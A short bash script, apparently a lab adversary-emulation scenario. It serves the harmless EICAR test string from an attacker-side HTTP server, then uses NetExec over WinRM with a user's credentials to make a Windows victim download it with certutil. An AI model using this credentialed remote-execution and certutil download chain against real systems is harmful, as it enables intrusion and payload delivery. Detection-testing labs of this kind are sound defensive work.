#!/usr/bin/env bash
set -uo pipefail
cd "$(dirname "$0")"
source ../lab.env 2>/dev/null || { echo "copy scenarios/lab.env.example to scenarios/lab.env"; exit 1; }
WWW=$(mktemp -d)
P1='X5O!P%@AP[4\PZX54(P^)7CC)7}$'; P2='EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
printf '%s%s' "$P1" "$P2" > "$WWW/payload.txt"
( cd "$WWW" && timeout 120 python3 -m http.server "$ATTACKER_HTTP_PORT" ) &
sleep 1
nxc winrm "$VICTIM_WIN" -u jdoe -p "$JDOE_PASS" -x \
  "certutil.exe -urlcache -split -f http://$(hostname -I | awk '{print $1}'):$ATTACKER_HTTP_PORT/payload.txt C:\\Users\\Public\\Downloads\\eicar.com"
wait
